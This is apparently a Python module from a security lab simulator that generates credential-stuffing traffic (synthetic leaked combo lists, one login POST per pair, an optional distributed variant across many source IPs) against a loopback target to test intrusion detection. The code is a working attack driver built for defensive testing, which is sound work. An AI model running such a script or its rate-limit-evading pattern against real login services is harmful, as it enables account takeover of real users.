"""Credential stuffing - OWASP A07, CWE-307, MITRE T1110.004.

Credential stuffing is brute force's quieter cousin. Instead of hammering one
account with many passwords, the attacker replays username/password pairs
*leaked from other sites*, trying each pair **once**, betting that people reuse
passwords. It is often spread over many IPs to stay under per-IP rate alarms.

This simulator builds a synthetic "leaked combo list" (names/emails + common
passwords) in which about 3% of the pairs are real lab accounts, so a few
logins succeed when the IPS is off. Detection relies on behaviour: many
*distinct usernames* tried, each once, with a high login-failure ratio.

Variants: ``single`` (1-2 IPs, 2-8 req/s) and ``distributed`` (10-40 attacker
IPs, each slow - the realistic, hard-to-rate-limit case).
"""
from __future__ import annotations

from typing import Any

from aegis.attacks import payloads as pl
from aegis.attacks.common import (
    DEFAULT_TARGET, AttackConfig, AttackResult, Shot, drive, enc, make_config, new_result,
)

FAMILY = "credential_stuffing"
_DEFAULT_COUNT = 300

_VARIANTS: dict[str, dict[str, Any]] = {
    "single": {"rate": 5.0, "concurrency": 3, "src_n": 2},
    "distributed": {"rate": 12.0, "concurrency": 8, "src_n": 20},
}


def _classify(result: AttackResult, shot: Shot, status: int, headers: Any, text: str, elapsed: float) -> None:
    if status == 200:
        result.successes += 1
        cred = f"{shot.meta['identity']}:{shot.meta['password']}"
        valid = result.details.setdefault("valid_pairs", [])
        if cred not in valid and len(valid) < 50:
            valid.append(cred)


async def run(target: str = DEFAULT_TARGET, **kwargs: Any) -> AttackResult:
    """Run a credential-stuffing campaign against ``target`` (loopback only)."""
    variant = kwargs.get("variant") if kwargs.get("variant") in _VARIANTS else "single"
    v = _VARIANTS[variant]
    kwargs["variant"] = variant
    if kwargs.get("duration") is None and kwargs.get("count") is None:
        kwargs["count"] = _DEFAULT_COUNT

    cfg = make_config(FAMILY, target, kwargs, variant=variant, rate=v["rate"],
                      concurrency=v["concurrency"], src_n=v["src_n"])
    result = new_result(cfg, "stuffing")

    # Size the combo list so it covers the time/count budget even after sharding.
    approx = cfg.count if cfg.count else int(cfg.rate * (cfg.duration or 60.0)) + 50
    base_n = min(6000, max(200, approx * max(1, cfg.n_shards)))
    combos = pl.build_combo_list(base_n, cfg.seed, cfg.payload_shard or 0, cfg.n_shards)
    result.details["combo_size"] = len(combos)

    def plan_factory(_cfg: AttackConfig) -> list[Shot]:
        shots: list[Shot] = []
        for identity, password in combos:
            shots.append(Shot(
                "POST", "/login",
                body=f"username={enc(identity)}&password={enc(password)}",
                content_type="application/x-www-form-urlencoded",
                read_body=False, meta={"identity": identity, "password": password},
            ))
        return shots            # each pair is tried exactly once

    await drive(cfg, result, plan_factory(cfg), _classify)
    return result
